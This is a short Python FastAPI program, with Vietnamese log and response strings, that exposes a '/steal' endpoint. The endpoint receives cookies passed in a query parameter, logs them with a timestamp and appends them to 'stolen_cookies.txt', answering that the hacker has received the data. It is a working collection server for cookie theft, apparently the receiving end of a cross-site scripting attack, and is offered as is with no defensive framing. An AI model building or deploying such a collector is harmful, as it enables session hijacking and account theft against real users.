from fastapi import FastAPI
import datetime

app = FastAPI()

@app.get("/steal")
def steal(cookie: str = "No Cookie"):
    log_entry = f"[{datetime.datetime.now()}] ĐÃ LẤY ĐƯỢC: {cookie}\n"
    print(log_entry)
    with open("stolen_cookies.txt", "a") as f:
        f.write(log_entry)
    return {"status": "Hacker đã nhận được dữ liệu!"}